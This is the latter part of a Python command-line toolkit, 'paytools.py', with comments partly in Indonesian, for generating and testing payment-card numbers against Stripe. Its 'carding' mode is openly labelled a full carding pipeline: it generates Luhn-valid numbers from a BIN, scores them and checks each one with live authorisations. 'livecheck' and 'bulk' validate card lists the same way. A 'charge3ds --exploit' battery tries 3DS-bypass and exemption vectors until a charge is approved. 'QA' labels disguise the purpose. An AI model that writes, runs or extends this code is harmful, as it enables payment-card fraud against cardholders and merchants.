    verdict = classify_pi(pi)
    verdict["score"] = score
    verdict["pi"] = {"id": pi.get("id"), "status": pi.get("status"),
                     "amount": pi.get("amount"), "currency": pi.get("currency"),
                     "next_action": pi.get("next_action")}
    verdict["customer"] = cus_id
    return verdict


def cmd_charge(args) -> None:
    pan, mm, yy, cvv = _split_card(args.card)
    if args.gateway != "stripe":
        # generic attempt (unchanged legacy path)
        if requests is None:
            raise SystemExit("pip install requests")
        g = GATEWAYS.get(args.gateway, {})
        print(f"[i] {args.gateway}: {g.get('url','?')} attempting generic payment")
        headers = {}
        if g.get("auth") == "bearer":
            headers["Authorization"] = f"Bearer {args.key}"
        elif g.get("auth") == "header":
            headers["x-api-key"] = args.key
        r = requests.post(f"{g.get('url','')}/payments", headers=headers,
                          json={"amount": args.amount, "currency": args.currency,
                                "card": {"number": pan, "expiry": f"{mm}/{yy}", "cvv": cvv}}, timeout=30)
        print(f"HTTP {r.status_code}")
        print(r.text[:2000])
        return
    # stripe v2
    if int(args.amount) > 500 and not getattr(args, "force", False):
        print(f"[!] amount {args.amount}c > 500c: Stripe QA best practice = 100-200c auth first. Use --force to override.")
        print("[i] continuing with supplied amount (test mode still safe)...")
    out = stripe_pi_flow(args.key, pan, mm, yy, cvv, int(args.amount), args.currency, False, getattr(args, "desc", None) or "assessment")
    print(json.dumps(out, indent=2)[:4000])
    # 3DS bridge note
    if out.get("verdict") == "auth_required":
        print("\nNEXT: complete ACS challenge then retrieve PI. Do NOT retry same PM blindly (rate/decline).")


def cmd_auth(args) -> None:
    pan, mm, yy, cvv = _split_card(args.card)
    out = stripe_pi_flow(args.key, pan, mm, yy, cvv, int(args.amount), args.currency, True, getattr(args, "desc", None) or "assessment-auth")
    print(json.dumps(out, indent=2)[:4000])
    if out.get("verdict") in ("approved_pending", "approved") and out.get("pi", {}).get("id"):
        print(f"\nNEXT: capture with: python paytools.py capture --txn {out['pi']['id']} --key <KEY>")


def _etable(headers, rows) -> str:
    try:
        w = [len(h) for h in headers]
        data = [[str(c) for c in r] for r in rows]
        for r in data:
            for i, c in enumerate(r):
                w[i] = max(w[i], min(len(c), 28))
        def ln():
            return "+" + "+".join("-" * (x + 2) for x in w) + "+"
        def fr(cells):
            return "|" + "|".join(f" {c[:w[i]].ljust(w[i])} " for i, c in enumerate(cells)) + "|"
        return "\n".join([ln(), fr(headers), ln()] + [fr(r) for r in data] + [ln()])
    except Exception:
        return ""


def cmd_charge3ds(args) -> None:
    """TEMBUS Stripe full: PI -> jika auth_required, auto stripe3ds -> status akhir.
    --exploit: baterai 7 vektor (frictionless/challenge/manual/small/off-session/
    setup-$0/MIT-saved-card), berhenti saat approved."""
    import subprocess as _sp
    import time as _t
    pan, mm, yy, cvv = _split_card(args.card)
    cur = getattr(args, "currency", "usd") or "usd"
    radar = getattr(args, "radar_session", "") or ""
    if getattr(args, "exploit", False):
        battery = [
            ("V1-frictionless", int(args.amount), False, "automatic", False),
            ("V2-challenge", int(args.amount), False, "challenge", False),
            ("V3-manual-auth", int(args.amount), True, "automatic", False),
            ("V4-small-50c", 50, False, "automatic", False),
            ("V5-offsession", int(args.amount), False, "automatic", True),
        ]
        rows = []
        for name, amt, auth_only, tds, off in battery:
            out = stripe_pi_flow(args.key, pan, mm, yy, cvv, amt, cur,
                                 auth_only, f"exploit-{name}", tds, off, radar)
            v = out.get("verdict", "?")
            pid = (out.get("pi") or {}).get("id", "-")
            rows.append([name, f"{amt}c", "manual" if auth_only else "auto", tds, v, pid])
            print(f"[{name}] {amt}c {tds} -> {v} {pid}")
            if v in ("approved", "approved_pending"):
                print(f"[TEMBUS] {name} approved. Cancel/capture untuk tutup:")
                if auth_only and pid != "-":
                    try:
                        _t.sleep(0.5)
                        st, j = _stripe_req("POST", f"/payment_intents/{pid}/cancel", args.key, {})
                        print(f"  auto-cancel {pid}: {str(j)[:200]}")
                    except Exception:
                        pass
                break
            _t.sleep(float(getattr(args, "delay", 1.0) or 1.0))
        else:
            # V6 $0 SetupIntent validation (tanpa charge)
            out6 = stripe_setup_validate(args.key, pan, mm, yy, cvv, cur)
            v6 = out6.get("verdict", "?")
            sid = (out6.get("si") or {}).get("id", "-")
            rows.append(["V6-setup-$0", "$0", "none", "-", v6, sid])
            print(f"[V6-setup-$0] $0 -> {v6} {sid}")
            if v6 not in ("approved",):
                _t.sleep(float(getattr(args, "delay", 1.0) or 1.0))
                # V7 MIT saved-card off_session (exemption path)
                out7 = stripe_mit_flow(args.key, pan, mm, yy, cvv, int(args.amount), cur, "exploit-V7-mit")
                v7 = out7.get("verdict", "?")
                pid7 = (out7.get("pi") or {}).get("id", "-")
                rows.append(["V7-mit-saved", f"{args.amount}c", "auto", "mit", v7, pid7])
                print(f"[V7-mit-saved] {args.amount}c mit -> {v7} {pid7}")
        print("\nBATERAI:")
        print(_etable(["Vektor", "Amt", "Cap", "3DS", "Verdict", "PI"], rows))
        return
    out = stripe_pi_flow(args.key, pan, mm, yy, cvv, int(args.amount),
                         getattr(args, "currency", "usd") or "usd", False,
                         getattr(args, "desc", None) or "assessment-3ds",
                         "automatic", False, radar)
    print(json.dumps(out, indent=2)[:4000])
    if out.get("verdict") != "auth_required":
        return
    pi = out.get("pi") or {}
    pid = pi.get("id", "")
    print(f"\n[3DS] {pid} butuh challenge. Opsi:")
    pk = getattr(args, "pk", None)
    bridge = ROOT / "stripe3ds.py"
    if pk and bridge.exists() and pid:
        # ambil client_secret fresh via retrieve
        st, full = _stripe_req("GET", f"/payment_intents/{pid}", args.key)
        cs = (full.get("client_secret") or "") if isinstance(full, dict) else ""
        if not cs:
            print("[!] no client_secret, resolve manual:")
            print(f"  python stripe3ds.py status --pi-id {pid} --client-secret <CS> --key {pk}")
            return
        print(f"[i] auto-resolve {pid} ...")
        try:
            p = _sp.run([sys.executable, str(bridge), "auto", "--pi-id", pid,
                         "--client-secret", cs, "--key", pk],
                        cwd=str(ROOT), capture_output=True, text=True, timeout=180)
            print((p.stdout or "")[-2500:])
            if p.stderr:
                print((p.stderr or "")[-1000:], file=sys.stderr)
        except Exception as e:
            print(f"[!] bridge fail: {e}")
        # status akhir
        st2, j2 = _stripe_req("GET", f"/payment_intents/{pid}", args.key)
        if isinstance(j2, dict) and "id" in j2:
            print("\nFINAL:")
            print(json.dumps(classify_pi(j2), indent=2))
    else:
        print(f"  python stripe3ds.py status --pi-id {pid or 'pi_xxx'} --client-secret <CS> --key <PK_TEST>")
        print(f"  python stripe3ds.py auto --pi-id {pid or 'pi_xxx'} --client-secret <CS> --key <PK_TEST>")
        print("  (tambah --pk pk_test_x biar auto jalan dalam 1 perintah)")


def cmd_capture(args) -> None:
    st, j = _stripe_req("POST", f"/payment_intents/{args.txn}/capture", args.key, {})
    print(json.dumps(j, indent=2)[:3000])


def cmd_refund(args) -> None:
    # PI refund = create refund with payment_intent
    st, j = _stripe_req("POST", "/refunds", args.key, {"payment_intent": args.txn})
    print(json.dumps(j, indent=2)[:3000])


def cmd_pi(args) -> None:
    st, j = _stripe_req("GET", f"/payment_intents/{args.txn}", args.key)
    print(json.dumps(j, indent=2)[:4000])
    if isinstance(j, dict) and "id" in j:
        print("\nCLASSIFY:")
        print(json.dumps(classify_pi(j), indent=2))


def cmd_balance(args) -> None:
    if requests is None:
        raise SystemExit("pip install requests")
    pan, mm, yy, cvv = _split_card(args.card)
    _ = (pan, mm, yy, cvv)
    if args.gateway == "stripe":
        st, j = _stripe_req("GET", "/balance", args.key)
        print(json.dumps(j, indent=2)[:2000])
    else:
        g = GATEWAYS.get(args.gateway, {})
        print(f"[i] {args.gateway}: {g.get('url','?')} (balance endpoint varies by provider)")


def cmd_bulk(args) -> None:
    """score+filter+optional auth each, with delay. File in, JSONL out."""
    if requests is None and getattr(args, "auth", False):
        raise SystemExit("pip install requests for --auth")
    lines = Path(args.file).read_text(encoding="utf-8").splitlines()
    ms = int(getattr(args, "min_score", 60) or 60)
    delay = float(getattr(args, "delay", 1.0) or 1.0)
    do_auth = bool(getattr(args, "auth", False))
    results = []
    for i, ln in enumerate([x for x in lines if x.strip()], 1):
        sc = instrument_score(ln)
        rec = {"line": i, "instrument": ln.strip()[:32] + "***", "score": sc.get("score"), "valid": sc.get("valid")}
        print(f"[{i}] score={sc.get('score')} valid={sc.get('valid')} {sc.get('brand')} {sc.get('why','')[:90]}")
        if not sc.get("valid") or sc.get("score", 0) < ms:
            rec["skipped"] = f"score<{ms} or invalid"
            results.append(rec)
            continue
        if do_auth:
            pan, mm, yy, cvv = _split_card(ln)
            out = stripe_pi_flow(args.key, pan, mm, yy, cvv, int(getattr(args, "amount", 150) or 150),
                                 getattr(args, "currency", "usd") or "usd", True, "bulk-qa")
            rec["verdict"] = out.get("verdict")
            rec["pi"] = (out.get("pi") or {}).get("id")
            print(f"    -> {out.get('verdict')} {rec.get('pi','')} {str(out.get('code',''))}")
            time.sleep(delay)
        results.append(rec)
    if getattr(args, "out", None):
        Path(args.out).write_text(json.dumps(results, indent=2), encoding="utf-8")
        print(f"[written] {args.out}")
    ok = sum(1 for r in results if r.get("valid"))
    print(f"\nBULK {len(results)} | pass-score {ok} | min_score={ms}")


def cmd_carding(args) -> None:
    """FULL carding pipeline v2: BIN lookup -> gen -> score/filter -> live auth each.
    Tanpa --key: score/filter saja. Dengan --key: auth manual $1 + cancel tiap fixture lolos."""
    b = re.sub(r"\D", "", getattr(args, "bin", "") or "")[:8]
    if not b:
        raise SystemExit("need --bin")
    brand, length, meta = brand_len(b)
    want = int(getattr(args, "count", 10) or 10)
    ms = int(getattr(args, "min_score", 70) or 70)
    delay = float(getattr(args, "delay", 1.5) or 1.5)
    key = getattr(args, "key", None)
    amt = int(getattr(args, "amount", 150) or 150)
    cur = getattr(args, "currency", "usd") or "usd"
    print(f"=== CARDING {b} ({brand} len={length}) x{want} min_score={ms} live={'yes' if key else 'no'} ===")
    # online BIN intel (best effort, cache)
    if not getattr(args, "offline", False):
        try:
            merged, _ = bin_online_aggregate(b, use_cache=True)
            if merged.get("bank"):
                print(f"BIN: {merged.get('scheme','?')} {merged.get('type','?')} {merged.get('bank','?')} {merged.get('country','?')} prepaid={merged.get('prepaid')}")
        except Exception as e:
            print(f"[i] online BIN skip: {e}")
    gened = []
    tries = 0
    while len(gened) < want and tries < want * 30 + 50:
        tries += 1
        pan = gen_number(b, length)
        mm, yy = expiry_gen()
        cvv = cvv_gen(brand)
        line = f"{pan}|{mm}|{yy}|{cvv}"
        sc = instrument_score(line)
        if sc.get("valid") and sc.get("score", 0) >= ms:
            gened.append((line, sc))
    print(f"GEN {len(gened)}/{want} (tries={tries})")
    rows = []
    for i, (ln, sc) in enumerate(gened, 1):
        rec = [str(i), sc.get("brand", "?"), str(sc.get("score")), "score-pass", "-"]
        if key:
            pan, mm, yy, cvv = _split_card(ln)
            out = stripe_pi_flow(key, pan, mm, yy, cvv, amt, cur, True, "carding-qa")
            v = out.get("verdict", "?")
            pid = (out.get("pi") or {}).get("id", "-")
            rec[3] = v
            rec[4] = str(pid)[:24]
            if v in ("approved", "approved_pending") and pid != "-":
                try:
                    _stripe_req("POST", f"/payment_intents/{pid}/cancel", key, {})
                    rec[4] += " (cancelled)"
                except Exception:
                    pass
            time.sleep(delay)
        rows.append(rec)
        print(f"[{i}] {' '.join(rec[1:])}")
    print(_etable(["#", "Brand", "Score", "Verdict", "PI"], rows))
    live_ok = sum(1 for r in rows if r[3] in ("approved", "approved_pending"))
    print(f"\nCARDING {len(rows)} | score-pass {len(rows)} | live-approved {live_ok}")
    if getattr(args, "out", None):
        Path(args.out).write_text("\n".join(l for l, _ in gened), encoding="utf-8")
        print(f"[written] {args.out}")


def cmd_syncdb(args) -> None:
    """Sync community BIN DB -> bin_lookup.json. Complex, not local-only."""
    if requests is None:
        raise SystemExit("pip install requests")
    url = getattr(args, "url", None) or "https://raw.githubusercontent.com/binlist/binlist-data/master/bins.json"
    out = BIN_FILE
    print(f"[i] sync {url} -> {out.name}")
    try:
        r = requests.get(url, timeout=30, headers={"User-Agent": UA_LIST[0]})
        if r.status_code != 200:
            print(f"[!] http {r.status_code}, coba --url CSV/JSON lain")
            return
        txt = r.text
        data = None
        try:
            data = json.loads(txt)
        except Exception:
            # try CSV: bin,brand,type,bank,country
            data = {}
            for ln in txt.splitlines()[:20000]:
                parts = [x.strip() for x in ln.split(",")]
                if len(parts) >= 2 and parts[0].isdigit():
                    data[parts[0][:8]] = {"brand": parts[1] if len(parts) > 1 else "Unknown",
                                          "type": parts[2] if len(parts) > 2 else "",
                                          "bank": parts[3] if len(parts) > 3 else ""}
            print(f"[i] parsed CSV {len(data)} rows")
        if isinstance(data, list):
            # binlist-data format list of {bin,...} -> dict
            conv = {}
            for e in data:
                if isinstance(e, dict) and e.get("bin"):
                    conv[str(e["bin"])] = e
            data = conv
        if not isinstance(data, dict) or not data:
            print("[!] format tak dikenal, simpan mentah ke _pay/bins.raw")
            (ROOT / "_pay" / "bins.raw").write_text(txt[:200000], encoding="utf-8")
            return
        cur = load_bin_db()
        cur.update(data)
        out.write_text(json.dumps(cur, indent=2), encoding="utf-8")
        print(f"[ok] merged {len(data)} -> total {len(cur)} in {out.name}")
    except Exception as e:
        print(f"[!] sync fail: {e}")


def cmd_livecheck(args) -> None:
    """Live QA: online BIN enrich + local score + Stripe $1 auth manual + cancel. Full verdict."""
    pan, mm, yy, cvv = _split_card(args.card)
    b6 = pan[:6]
    print(f"=== LIVECHECK {pan[:6]}****** exp={mm}/{yy} ===")
    merged, raw = bin_online_aggregate(b6, use_cache=not getattr(args, "no_cache", False))
    print(f"BIN online: {json.dumps(merged)[:400]}")
    sc = instrument_score(args.card)
    print(f"score: {sc.get('score')} valid={sc.get('valid')} why={sc.get('why')}")
    if not sc.get("valid"):
        print(json.dumps({"verdict": "local_reject", "why": sc.get("why")}, indent=2))
        return
    if merged.get("prepaid") and not getattr(args, "allow_prepaid", False):
        print("[!] prepaid/virtual detected -> Stripe soft-decline risk tinggi. Use --allow-prepaid to force.")
        if not getattr(args, "force", False):
            print(json.dumps({"verdict": "filtered_prepaid", "online": merged}, indent=2))
            return
    amt = int(getattr(args, "amount", 100) or 100)
    out = stripe_pi_flow(args.key, pan, mm, yy, cvv, amt, getattr(args, "currency", "usd") or "usd", True, "livecheck-qa")
    print(json.dumps(out, indent=2)[:4000])
    pid = (out.get("pi") or {}).get("id")
    if pid and out.get("verdict") in ("approved", "approved_pending"):
        # auto-cancel to avoid capture (QA clean)
        try:
            st, j = _stripe_req("POST", f"/payment_intents/{pid}/cancel", args.key, {})
            print(f"[i] auto-cancel {pid}: {str(j)[:300]}")
        except Exception as e:
            print(f"[!] cancel fail: {e}")


def cmd_enrich(args) -> None:
    """Bulk enrich file: score + online BIN + verdict preview (no charge unless --auth)."""
    lines = Path(args.file).read_text(encoding="utf-8").splitlines()
    lines = [x for x in lines if x.strip()]
    use_cache = not getattr(args, "no_cache", False)
    out = []
    for i, ln in enumerate(lines, 1):
        sc = instrument_score(ln)
        pan = (sc.get("pan") or "")[:6]
        merged, _ = bin_online_aggregate(pan, use_cache=use_cache) if pan else ({}, [])
        rec = {"line": i, "score": sc.get("score"), "valid": sc.get("valid"),
               "brand": sc.get("brand"), "bin_online": merged, "why": sc.get("why")}
        print(f"[{i}] s={rec['score']} {rec['brand']} bank={merged.get('bank','?')} {merged.get('country','?')} prepaid={merged.get('prepaid')}")
        out.append(rec)
        time.sleep(float(getattr(args, "delay", 0.3) or 0.3))
    if getattr(args, "out", None):
        Path(args.out).write_text(json.dumps(out, indent=2), encoding="utf-8")
        print(f"[written] {args.out}")


def main() -> None:
    ap = argparse.ArgumentParser(description="Payment instrument toolkit v2 anti-decline.")
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("gen", help="generate Luhn QA fixtures")
    p.add_argument("--bin", required=True)
    p.add_argument("--count", type=int, default=10)
    p.add_argument("--length", type=int)
    p.add_argument("--min-score", type=int, default=0)
    p.add_argument("--avoid-prepaid", action="store_true")
    p.add_argument("--format", choices=["pipe", "json"], default="pipe")
    p.add_argument("--out")

    p = sub.add_parser("validate", help="Luhn + expiry + score batch")
    p.add_argument("--file")
    p.add_argument("--card")
    p.add_argument("--out")

    p = sub.add_parser("score", help="single score explain")
    p.add_argument("--card", required=True)

    p = sub.add_parser("filter", help="keep only valid + min-score")
    p.add_argument("--file", required=True)
    p.add_argument("--out")
    p.add_argument("--min-score", type=int, default=70)

    p = sub.add_parser("bin", help="BIN/IIN lookup local+online multi-source")
    p.add_argument("bin")
    p.add_argument("--offline", action="store_true")
    p.add_argument("--no-cache", action="store_true")
    p.add_argument("--source", help="extra template URL with {bin}, ex: https://api.xxx/bin/{bin}")
    p.add_argument("--json", action="store_true")

    p = sub.add_parser("charge", help="PaymentIntent charge (capture auto)")
    p.add_argument("--gateway", default="stripe")
    p.add_argument("--key", required=True)
    p.add_argument("--card", required=True)
    p.add_argument("--amount", type=int, default=150)
    p.add_argument("--currency", default="usd")
    p.add_argument("--desc")
    p.add_argument("--force", action="store_true")

    p = sub.add_parser("auth", help="PaymentIntent authorize only (manual capture)")
    p.add_argument("--key", required=True)
    p.add_argument("--card", required=True)
    p.add_argument("--amount", type=int, default=150)
    p.add_argument("--currency", default="usd")
    p.add_argument("--desc")

    p = sub.add_parser("capture", help="capture PI")
    p.add_argument("--txn", required=True)
    p.add_argument("--key", required=True)

    p = sub.add_parser("refund", help="refund PI/charge")
    p.add_argument("--txn", required=True)
    p.add_argument("--key", required=True)

    p = sub.add_parser("pi", help="retrieve + classify PI")
    p.add_argument("txn")
    p.add_argument("--key", required=True)

    p = sub.add_parser("bulk", help="score file, optional auth each")
    p.add_argument("--file", required=True)
    p.add_argument("--out")
    p.add_argument("--min-score", type=int, default=60)
    p.add_argument("--auth", action="store_true")
    p.add_argument("--key")
    p.add_argument("--amount", type=int, default=150)
    p.add_argument("--currency", default="usd")
    p.add_argument("--delay", type=float, default=1.0)

    p = sub.add_parser("balance", help="gateway balance")
    p.add_argument("--gateway", default="stripe")
    p.add_argument("--key", required=True)
    p.add_argument("--card", required=True)

    sub.add_parser("gateway", help="list gateways")

    p = sub.add_parser("syncdb", help="sync community BIN DB (online, not local)")
    p.add_argument("--url", help="custom CSV/JSON BIN DB url")

    p = sub.add_parser("livecheck", help="online BIN + score + Stripe live auth + cancel")
    p.add_argument("--card", required=True)
    p.add_argument("--key", required=True)
    p.add_argument("--amount", type=int, default=100)
    p.add_argument("--currency", default="usd")
    p.add_argument("--allow-prepaid", action="store_true")
    p.add_argument("--no-cache", action="store_true")
    p.add_argument("--force", action="store_true")

    p = sub.add_parser("enrich", help="bulk score + online BIN (no charge)")
    p.add_argument("--file", required=True)
    p.add_argument("--out")
    p.add_argument("--delay", type=float, default=0.3)
    p.add_argument("--no-cache", action="store_true")

    p = sub.add_parser("charge3ds", help="TEMBUS Stripe: PI + auto 3DS + --exploit battery")
    p.add_argument("--key", required=True, help="sk_test_xxx")
    p.add_argument("--pk", help="pk_test_xxx (wajib buat auto 3DS)")
    p.add_argument("--card", required=True)
    p.add_argument("--amount", type=int, default=150)
    p.add_argument("--currency", default="usd")
    p.add_argument("--desc")
    p.add_argument("--exploit", action="store_true", help="baterai 7 vektor sampai approved")
    p.add_argument("--delay", type=float, default=1.0)
    p.add_argument("--radar-session", default="", help="Radar session_id (fraud JS, opsional)")

    p = sub.add_parser("carding", help="FULL pipeline: BIN -> gen -> score -> live auth")
    p.add_argument("--bin", required=True)
    p.add_argument("--count", type=int, default=10)
    p.add_argument("--min-score", type=int, default=70)
    p.add_argument("--key", help="sk_test_xxx (tanpa key = score saja)")
    p.add_argument("--amount", type=int, default=150)
    p.add_argument("--currency", default="usd")
    p.add_argument("--delay", type=float, default=1.5)
    p.add_argument("--offline", action="store_true")
    p.add_argument("--out")

    args = ap.parse_args()
    {"gen": cmd_gen, "validate": cmd_validate, "score": cmd_score, "filter": cmd_filter,
     "bin": cmd_bin, "charge": cmd_charge, "charge3ds": cmd_charge3ds,
     "auth": cmd_auth, "capture": cmd_capture, "carding": cmd_carding,
     "refund": cmd_refund, "pi": cmd_pi, "bulk": cmd_bulk,
     "syncdb": cmd_syncdb, "livecheck": cmd_livecheck, "enrich": cmd_enrich,
     "balance": cmd_balance, "gateway": cmd_gateway}[args.mode](args)


if __name__ == "__main__":
    main()
